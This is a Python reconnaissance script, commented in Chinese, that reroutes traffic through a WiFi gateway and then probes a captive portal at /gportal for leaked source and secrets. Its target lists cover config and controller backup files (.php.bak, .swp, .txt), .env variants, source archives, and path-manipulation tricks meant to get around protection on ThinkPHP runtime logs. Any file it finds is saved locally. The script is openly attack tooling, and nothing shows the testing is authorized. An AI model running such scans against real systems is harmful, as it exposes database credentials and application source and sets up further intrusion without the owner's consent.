#!/usr/bin/env python3
"""找 Portal 源码的非 .php 副本：配置备份、controller 副本、.env 变体、runtime 绕过"""
import socket, subprocess, re, sys, time, os

BASE = "/root/workspace/v4"
OUT  = os.path.join(BASE, "src_hunt.txt")
ART  = os.path.join(BASE, "artifacts")
os.makedirs(ART, exist_ok=True)
LOG  = open(OUT, "a", encoding="utf-8")
def p(*a):
    s = " ".join(str(x) for x in a); print(s, flush=True); LOG.write(s + "\n"); LOG.flush()

P = "10.101.0.3"; GW = "172.25.0.1"
PRE = "/gportal"

def ip_of():
    try:
        o = subprocess.run(["ip","addr","show","wlan0"], capture_output=True, text=True).stdout
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", o)
        return m.group(1) if m else None
    except Exception:
        return None

def set_route():
    for c in (["ip","route","replace","172.25.0.0/16","dev","wlan0","scope","link","table","500"],
              ["ip","route","replace","10.101.0.0/24","via",GW,"dev","wlan0","table","500"],
              ["ip","route","replace","default","via",GW,"dev","wlan0","table","500"],
              ["ip","rule","del","pref","7900"], ["ip","rule","del","pref","7901"],
              ["ip","rule","add","to","10.101.0.3/32","lookup","500","pref","7900"],
              ["ip","rule","add","to","172.25.0.0/16","lookup","500","pref","7901"]):
        subprocess.run(c, capture_output=True)

def ready():
    if not ip_of(): return False
    s = socket.socket(); s.settimeout(4)
    try:
        s.connect((P, 80)); return True
    except Exception:
        return False
    finally:
        s.close()

def get(path, t=9):
    s = socket.socket(); s.settimeout(t)
    try:
        s.connect((P, 80))
        s.sendall(("GET " + path + " HTTP/1.0\r\nHost: " + P +
                   "\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n").encode())
        d = b""
        while len(d) < 300000:
            c = s.recv(16384)
            if not c: break
            d += c
        raw = d.decode("latin1", "replace")
        head, _, body = raw.partition("\r\n\r\n")
        code = 0
        m = re.search(r"HTTP/[\d.]+\s+(\d+)", head)
        if m: code = int(m.group(1))
        return code, body
    except Exception as e:
        return 0, "ERR " + str(e)
    finally:
        s.close()

# ---------- 探测列表 ----------
TARGETS = []

# A. 配置文件备份
for f in ["config/database", "config/app", "application/database", "application/config"]:
    for suf in [".php.bak", ".php.txt", ".php~", ".php.swp", ".php.old",
                ".php.orig", ".php.save", ".php.bak1", ".txt", ".bak"]:
        TARGETS.append(PRE + "/" + f + suf)

# B. ThinkPHP 5.1 常见控制器副本
for c in ["application/web/controller/Login",
          "application/web/controller/Base",
          "application/web/controller/Index",
          "application/index/controller/Index",
          "application/web/controller/Portal",
          "application/api/controller/Base"]:
    for suf in [".php.bak", ".php.txt", ".php~", ".txt"]:
        TARGETS.append(PRE + "/" + c + suf)

# C. .env 变体
for e in [".env.bak", ".env.txt", ".env.old", ".env.local", ".env.dev",
          ".env.production", "env", "env.txt", ".environment", "config.env"]:
    TARGETS.append(PRE + "/" + e)

# D. 备份包
for z in ["gportal.tar.gz", "source.zip", "src.zip", "backup.tar.gz",
          "www.tar.gz", "site.zip", "app.zip", "code.zip"]:
    TARGETS.append(PRE + "/" + z)

# E. runtime 绕过
for r in ["runtime/./log/202612/18.log", "runtime//log/202612/18.log",
          "runtime/log/202612/18.log.", "runtime/log/202612/18.log.txt",
          "runtime/log/202612/18.log.bak", "runtime/log/202612/1.log",
          "runtime/log/2026/12/18.log", "runtime/log/20261218.log"]:
    TARGETS.append(PRE + "/" + r)

# F. 配置的无后缀副本
for f in ["config/database", "config/app", "config/cache", "config/radius"]:
    TARGETS.append(PRE + "/" + f)

def main():
    p("\n" + "=" * 70)
    p("src_hunt 找源码非 php 副本 " + time.strftime("%H:%M:%S"))
    for _ in range(7200):
        if ready(): break
        time.sleep(2)
    else:
        p("等WiFi超时"); return
    set_route()
    p("就绪 IP=" + str(ip_of()))
    p("共 " + str(len(TARGETS)) + " 个目标")
    p("")

    hits = []
    for i, path in enumerate(TARGETS, 1):
        if not ready():
            p("网断，已测 %d/%d，停止" % (i-1, len(TARGETS)))
            break
        code, body = get(path)
        real = (code == 200 and len(body) > 30
                and "not found!" not in body[:30]
                and "File not found" not in body[:60])
        if real:
            fn = os.path.join(ART, "src_" + path.replace("/", "_")[:70])
            open(fn, "w", encoding="utf-8").write(body)
            hits.append((path, code, len(body), fn))
            p("  🟢 %d %6dB %s" % (code, len(body), path))
            p("      -> %s" % fn)
            p("      %r" % body[:200])
        elif code not in (404, 0):
            p("  .. %d %6dB %s" % (code, len(body), path))
        time.sleep(2.2)

    p("\n" + "=" * 70)
    p("命中 " + str(len(hits)) + " 个")
    for path, code, ln, fn in hits:
        p("  %s  %dB  %s" % (path, ln, fn))
    p("DONE " + time.strftime("%H:%M:%S"))

if __name__ == "__main__":
    main()
